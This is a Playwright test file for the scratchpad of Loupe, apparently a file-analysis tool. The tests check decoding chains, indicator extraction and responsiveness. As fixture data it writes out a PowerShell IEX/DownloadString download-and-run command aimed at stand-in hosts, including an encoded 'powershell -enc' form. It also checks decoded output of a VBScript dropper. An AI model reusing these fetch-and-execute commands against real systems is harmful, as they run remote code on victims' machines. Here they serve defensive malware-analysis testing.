// ════════════════════════════════════════════════════════════════════════════
// scratchpad.spec.ts — the scratchpad (src/app/app-scratchpad.js): text
// pasted in, steps added and their outputs shown; a selection sent from a
// viewer; Auto laying Loupe's layers down as steps; a hand edit that the
// next steps run on; a decoded PE opened in the analyser with the way
// back to the scratchpad, chain intact; and a large input that leaves the
// page responsive.
// ════════════════════════════════════════════════════════════════════════════

import { test, expect, Page } from '@playwright/test';
import * as fs from 'node:fs';
import * as path from 'node:path';
import { gotoBundle, REPO_ROOT } from '../helpers/playwright-helpers';

async function drop(page: Page, rel: string): Promise<void> {
  const b64 = fs.readFileSync(path.join(REPO_ROOT, rel)).toString('base64');
  await page.evaluate(async ({ b64, name }) => {
    const bin = atob(b64);
    const u8 = new Uint8Array(bin.length);
    for (let i = 0; i < bin.length; i++) u8[i] = bin.charCodeAt(i);
    const dt = new DataTransfer();
    dt.items.add(new File([u8], name, { lastModified: 1 }));
    for (const t of ['dragenter', 'dragover', 'drop']) {
      window.dispatchEvent(new DragEvent(t, { bubbles: true, cancelable: true, dataTransfer: dt }));
    }
    await new Promise(r => setTimeout(r, 0));
    await (window as any).__loupeTest.waitForIdle();
  }, { b64, name: path.basename(rel) });
  await settle(page);
}

async function settle(page: Page): Promise<void> {
  await page.waitForFunction(() => {
    const a = (window as any).app;
    return !a._openInnerFileInFlight && !a._scratchRunP
      && !(a._scratchTimers && a._scratchTimers.size)
      && document.getElementById('loading')!.classList.contains('hidden');
  });
  await page.evaluate(() => (window as any).__loupeTest.waitForIdle());
}

// The text of step `n`'s output (1-based), as the card shows it.
async function stepText(page: Page, n: number): Promise<string> {
  return page.evaluate((n) => {
    const card = document.querySelectorAll('#scratch-root .sp-step')[n - 1];
    if (!card) return '';
    const ta = card.querySelector('.sp-out textarea') as HTMLTextAreaElement | null;
    if (ta) return ta.value;
    const pre = card.querySelector('.sp-out pre');
    return pre ? pre.textContent || '' : '';
  }, n);
}

// Select `needle` in the shown viewer (its text may be split over many
// highlighted spans) and let the selection chips appear.
async function selectInViewer(page: Page, needle: string): Promise<string> {
  return page.evaluate((needle) => {
    const root = document.getElementById('page-container')!;
    const walker = document.createTreeWalker(root, NodeFilter.SHOW_TEXT);
    const nodes: Text[] = [];
    let all = '';
    const starts: number[] = [];
    while (walker.nextNode()) {
      const t = walker.currentNode as Text;
      starts.push(all.length);
      nodes.push(t);
      all += t.data;
    }
    const at = all.indexOf(needle);
    if (at < 0) return '';
    const find = (pos: number): [Text, number] => {
      let i = 0;
      while (i + 1 < nodes.length && starts[i + 1] <= pos) i++;
      return [nodes[i], pos - starts[i]];
    };
    const [sn, so] = find(at);
    // The end: the node the last character is in.
    const last = find(at + needle.length - 1);
    const en = last[0], eo = last[1] + 1;
    const range = document.createRange();
    range.setStart(sn, so);
    range.setEnd(en, eo);
    const sel = window.getSelection()!;
    sel.removeAllRanges();
    sel.addRange(range);
    document.dispatchEvent(new Event('selectionchange'));
    return sel.toString();
  }, needle);
}

async function openScratchpad(page: Page): Promise<void> {
  await page.click('#btn-open');
  await page.click('[data-open-id="open-scratchpad"]');
  await expect(page.locator('#scratch-root .scratchpad')).toBeVisible();
}

async function addStep(page: Page, query: string): Promise<void> {
  await page.click('#scratch-root .sp-add');
  await page.fill('.sp-picker-search', query);
  await page.keyboard.press('Enter');
  await settle(page);
}

test.describe('scratchpad', () => {
  test.beforeEach(async ({ page }) => { await gotoBundle(page); });

  test('paste, add steps, see each output and the indicators beside it', async ({ page }) => {
    await openScratchpad(page);
    expect(await page.evaluate(() => document.body.classList.contains('has-scratchpad'))).toBe(true);
    const cmd = "IEX (New-Object Net.WebClient).DownloadString('http://paste.example.invalid/a.ps1')";
    const b64 = Buffer.from(cmd, 'utf16le').toString('base64');
    // A paste on the page fills the empty input.
    await page.evaluate((text) => {
      const ev = new Event('paste', { bubbles: true, cancelable: true }) as any;
      ev.clipboardData = { files: [], items: [], types: ['text/plain'], getData: (t: string) => (t === 'text/plain' ? text : '') };
      document.body.dispatchEvent(ev);
    }, 'powershell -enc ' + b64);
    await settle(page);
    await expect(page.locator('#scratch-root .sp-input-card textarea')).toHaveValue('powershell -enc ' + b64);
    // The hint panel recognises the blob.
    await expect(page.locator('#scratch-root .sp-hint', { hasText: 'Extract the Base64 blob' })).toBeVisible();
    await addStep(page, 'extract');
    expect(await stepText(page, 1)).toBe(b64);
    await addStep(page, 'encodedcommand');
    expect(await stepText(page, 2)).toBe(cmd);
    await expect(page.locator('#scratch-root .sp-ioc-val', { hasText: 'http://paste.example.invalid/a.ps1' })).toBeVisible();
    // The workspace has the scratchpad as an entry of its own.
    const tiles = await page.evaluate(() => (window as any).app.workspace.entries.map((e: any) => e.kind));
    expect(tiles).toEqual(['scratchpad']);
    // A failed step says why, and the steps after it wait.
    await page.evaluate(() => {
      const ta = document.querySelector('#scratch-root .sp-input-card textarea') as HTMLTextAreaElement;
      ta.value = 'powershell -enc ###';
      ta.dispatchEvent(new Event('input', { bubbles: true }));
    });
    await settle(page);
    await expect(page.locator('#scratch-root .sp-step').nth(0).locator('.sp-step-status')).toContainText('Nothing of that kind');
    await expect(page.locator('#scratch-root .sp-step').nth(1).locator('.sp-step-status')).toContainText('Waiting for step 1');
  });

  test('a selection in a viewer goes to a new scratchpad; Back to the file from its link', async ({ page }) => {
    await drop(page, 'examples/windows-scripts/ps-obfuscation.ps1');
    const iocs = await page.evaluate(() => (window as any).app.findings.interestingStrings.length);
    const picked = await selectInViewer(page, "$cmd1 = 'Inv' + 'oke' + '-Web' + 'Req' + 'uest'");
    expect(picked).toBe("$cmd1 = 'Inv' + 'oke' + '-Web' + 'Req' + 'uest'");
    await expect(page.locator('.loupe-scratch-chip')).toBeVisible();
    await page.click('.loupe-scratch-chip');
    await settle(page);
    await expect(page.locator('#scratch-root .sp-input-card textarea')).toHaveValue(picked);
    await expect(page.locator('#scratch-root .sp-from')).toContainText('selection of ps-obfuscation.ps1');
    await addStep(page, 'fold');
    expect(await stepText(page, 1)).toBe("$cmd1 = 'Invoke-WebRequest'");
    const kinds = await page.evaluate(() => (window as any).app.workspace.entries.map((e: any) => e.kind + ':' + e.name));
    expect(kinds).toEqual(['file:ps-obfuscation.ps1', 'scratchpad:Scratchpad · selection of ps-obfuscation.ps1']);
    // The "from" link shows the file again; the scratchpad stays in the workspace.
    await page.click('#scratch-root .sp-from-link');
    await settle(page);
    expect(await page.evaluate(() => (window as any).app._fileMeta.name)).toBe('ps-obfuscation.ps1');
    // The file's analysis is as it was.
    expect(await page.evaluate(() => (window as any).app.findings.interestingStrings.length)).toBe(iocs);
    expect(await page.evaluate(() => document.body.classList.contains('has-scratchpad'))).toBe(false);
    await page.click('#btn-ws');
    await page.locator('.ws-tile', { hasText: 'Scratchpad' }).locator('.ws-tile-open').click();
    await settle(page);
    expect(await stepText(page, 1)).toBe("$cmd1 = 'Invoke-WebRequest'");
  });

  test('Auto lays Loupe\'s layers down as steps the analyst can change', async ({ page }) => {
    await drop(page, 'examples/windows-scripts/encoded-powershell.bat');
    await page.click('#btn-scratchpad');
    await settle(page);
    await page.click('#scratch-root .sp-auto');
    await settle(page);
    const ops = await page.evaluate(() => Array.from(document.querySelectorAll('#scratch-root .sp-step')).map(e => (e as HTMLElement).dataset.op));
    expect(ops).toEqual(['from-base64', 'from-utf16']);
    expect(await stepText(page, 2)).toBe("IEX (New-Object Net.WebClient).DownloadString('http://evil.example.com/payload.ps1')");
    await expect(page.locator('#scratch-root .sp-step').nth(0).locator('.sp-badge-scope')).toContainText('on a selection');
    // An ordinary step: switch it off and the next one reads its input.
    await page.locator('#scratch-root .sp-step').nth(1).locator('.sp-toggle input').uncheck();
    await settle(page);
    await expect(page.locator('#scratch-root .sp-step').nth(1).locator('.sp-step-status')).toContainText('Off');
  });

  test('Auto on a VBScript dropper: one step, Loupe\'s VBScript evaluator', async ({ page }) => {
    await drop(page, 'examples/windows-scripts/vbs-chr-strreverse.vbs');
    await page.click('#btn-scratchpad');
    await settle(page);
    await page.click('#scratch-root .sp-auto');
    await settle(page);
    const ops = await page.evaluate(() => Array.from(document.querySelectorAll('#scratch-root .sp-step')).map(e => (e as HTMLElement).dataset.op));
    expect(ops).toEqual(['deob-vbs']);
    expect(await stepText(page, 1)).toContain('u = "https://downloads.example.invalid/stage2.ps1"');
    expect(await stepText(page, 1)).toContain('Set sh = CreateObject("WScript.Shell")');
  });

  test('a selection decoded in place, a hand edit, and the next step runs on the edit', async ({ page }) => {
    await drop(page, 'examples/windows-scripts/vbs-chr-strreverse.vbs');
    await page.click('#btn-scratchpad');
    await settle(page);
    await addStep(page, 'character codes');
    expect(await stepText(page, 1)).toContain('u = "https://" & StrReverse("dilavni.elpmaxe.sdaolnwod")');
    // Select the reversed literal in step 1's output and reverse it in place.
    const ta = page.locator('#scratch-root .sp-step').nth(0).locator('textarea');
    await ta.evaluate((el: HTMLTextAreaElement) => {
      const at = el.value.indexOf('"dilavni');
      el.focus();
      el.setSelectionRange(at, at + '"dilavni.elpmaxe.sdaolnwod"'.length);
      el.dispatchEvent(new Event('select'));
    });
    await expect(page.locator('#scratch-root .sp-selbar')).toBeVisible();
    await page.locator('#scratch-root .sp-selbar button', { hasText: 'Reverse' }).click();
    await settle(page);
    expect(await stepText(page, 2)).toContain('StrReverse("downloads.example.invalid")');
    // Edit step 2's output by hand: take the StrReverse( … ) call away.
    await page.locator('#scratch-root .sp-step').nth(1).locator('textarea').evaluate((el: HTMLTextAreaElement) => {
      el.focus();
      el.value = el.value.replace('StrReverse("downloads.example.invalid")', '"downloads.example.invalid"');
      el.dispatchEvent(new Event('input', { bubbles: true }));
      el.blur();
    });
    await settle(page);
    await expect(page.locator('#scratch-root .sp-step').nth(1).locator('.sp-badge-edit')).toContainText('edited by hand');
    // Continue: fold the concatenation of the edited text.
    await addStep(page, 'fold string');
    expect(await stepText(page, 3)).toContain('u = "https://downloads.example.invalid" & Replace(');
    // Undo the edit: step 3 runs on the unedited text again.
    await page.locator('#scratch-root .sp-step').nth(1).locator('.sp-badge-act', { hasText: 'Undo' }).click();
    await settle(page);
    expect(await stepText(page, 3)).toContain('u = "https://" & StrReverse("downloads.example.invalid")');
  });

  test('a step\'s output opens in the analyser as a file, with the way back to the chain', async ({ page }) => {
    await drop(page, 'examples/encoded-payloads/encoded-base64-pe.txt');
    await page.click('#btn-scratchpad');
    await settle(page);
    await addStep(page, 'extract');
    await addStep(page, 'from base64');
    await expect(page.locator('#scratch-root .sp-step').nth(1).locator('.sp-hex')).toBeVisible();
    await expect(page.locator('#scratch-root .sp-hint', { hasText: 'Windows program' })).toBeVisible();
    await page.locator('#scratch-root .sp-step').nth(1).locator('.sp-open').click();
    await settle(page);
    const r = await page.evaluate(() => (window as any).__loupeTest.dumpResult());
    expect(r.dispatchId).toBe('pe');
    expect(await page.evaluate(() => document.body.classList.contains('has-scratchpad'))).toBe(false);
    const crumbs = await page.locator('#breadcrumbs .crumb').allTextContents();
    expect(crumbs[0]).toContain('Scratchpad');
    expect(crumbs[crumbs.length - 1]).toContain('scratchpad-step2.bin');
    await page.locator('#breadcrumbs .crumb').first().click();
    await settle(page);
    expect(await page.evaluate(() => document.body.classList.contains('has-scratchpad'))).toBe(true);
    const ops = await page.evaluate(() => Array.from(document.querySelectorAll('#scratch-root .sp-step')).map(e => (e as HTMLElement).dataset.op));
    expect(ops).toEqual(['extract', 'from-base64']);
    await expect(page.locator('#scratch-root .sp-step').nth(1).locator('.sp-hex')).toContainText('4d 5a');
  });

  test('a 5 MB input leaves the page responsive', async ({ page }) => {
    await openScratchpad(page);
    const t = await page.evaluate(async () => {
      const app = (window as any).app;
      const s = app._scratchCurrent;
      // 5 MB of minified-looking script with a Base64 blob at the end.
      const line = 'var a=function(b){return b.split("").reverse().join("")};a("lleh"+"srewop");';
      let big = '';
      while (big.length < 5 * 1024 * 1024) big += line;
      big += '\nx="' + btoa('http://big.example.invalid/end') + '";';
      const t0 = performance.now();
      app._scratchSetInput(s, { text: big });
      const tSet = performance.now() - t0;
      return { tSet, len: big.length };
    });
    expect(t.len).toBeGreaterThan(5 * 1024 * 1024);
    await settle(page);
    // Too large to edit in place: shown read-only, used whole.
    await expect(page.locator('#scratch-root .sp-input-card .sp-cap')).toContainText('Too large to edit');
    // Steps over the big text: replace, then keep the last line.
    await addStep(page, 'find and replace');
    await page.locator('#scratch-root .sp-step').nth(0).locator('.sp-param-text input').first().fill('reverse');
    await settle(page);
    await addStep(page, 'slice');
    await page.locator('#scratch-root .sp-step').nth(1).locator('.sp-param-text input').first().fill('-1');
    await settle(page);
    expect(await stepText(page, 2)).toBe('x="' + Buffer.from('http://big.example.invalid/end').toString('base64') + '";');
    // Typing into a step's parameter: each keystroke returns quickly
    // (the chain waits for a pause), and the chain then finishes.
    const field = page.locator('#scratch-root .sp-step').nth(0).locator('.sp-param-text input').nth(1);
    const t0 = Date.now();
    await field.pressSequentially('XYZ', { delay: 30 });
    const typing = Date.now() - t0;
    expect(typing).toBeLessThan(2000);
    const lag = await page.evaluate(async () => {
      // The event loop keeps turning while the chain runs.
      const worst: number[] = [];
      for (let i = 0; i < 20; i++) {
        const a = performance.now();
        await new Promise(r => setTimeout(r, 0));
        worst.push(performance.now() - a);
      }
      return Math.max(...worst);
    });
    expect(lag).toBeLessThan(1500);
    await settle(page);
    expect(await stepText(page, 2)).toContain('x="');
  });
});
